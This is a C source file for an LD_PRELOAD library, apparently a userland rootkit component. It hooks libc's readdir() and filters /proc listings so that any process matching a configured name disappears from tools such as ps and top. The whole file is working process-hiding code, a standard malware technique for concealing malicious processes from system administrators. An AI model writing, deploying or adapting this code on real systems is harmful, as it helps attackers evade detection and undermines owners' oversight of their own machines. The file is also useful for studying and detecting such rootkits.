#define _GNU_SOURCE

#include <stdio.h>
#include <unistd.h>
#include <limits.h>
#include <string.h>
#include <ctype.h>
#include <stdint.h>
#include <stdbool.h>
#include <dlfcn.h>
#include <dirent.h>
#include <sys/types.h>
#include "process_hider.h"

int is_pid(const char *name) {
    if (*name == '\0')
        return 0;

    for (const char *p = name; *p; p++) {
        if (!isdigit((unsigned char)*p))
        return 0;
    }

    return 1;
}


int get_process_name(const char *pid, char *name, size_t size) {
    char path[256];
    char line[512];
    char temp[16];

    if (name == NULL || size == 0)
        return 0;


    snprintf(path, sizeof(path), "/proc/%s/status", pid);

    FILE *f = fopen(path, "r");
    if (!f)
        return 0;

    while (fgets(line, sizeof(line), f)) {
        if (strncmp(line, "Name:", 5) == 0) {
            if (sscanf(line, "Name:\t%15s", temp) == 1) {
                snprintf(name , size , "%s" , temp);
                fclose(f);
                return 1;
            }
            break;
        }
    }

    fclose(f);
    return 0;
}


int fd_is_proc(int fd) {
    char link_path[64];
    char target[PATH_MAX];

    snprintf(link_path, sizeof(link_path), "/proc/self/fd/%d", fd);

    ssize_t n = readlink(link_path, target, sizeof(target) - 1);

    if (n == -1)
        return 0;

    target[n] = '\0';

    return strcmp(target, "/proc") == 0;
}


struct dirent *readdir(DIR *dir) {
    static readdir_fn real_readdir = NULL;

    if (real_readdir == NULL) {
        real_readdir = (readdir_fn)dlsym(RTLD_NEXT, "readdir");
        if (real_readdir == NULL) {
            fprintf(stderr, "dlsym: %s\n", dlerror());
            return NULL;
        }
    }

    if (!fd_is_proc(dirfd(dir)))
        return real_readdir(dir);

    struct dirent *entry;
    while ((entry = real_readdir(dir)) != NULL) {
        if (!is_pid(entry->d_name))
            return entry;

        char process_name[16];
        if (get_process_name(entry->d_name, process_name, sizeof(process_name)) && strcmp(process_name, PROCESS_NAME) == 0)
            continue; 

        return entry;
    }
    return NULL;
}   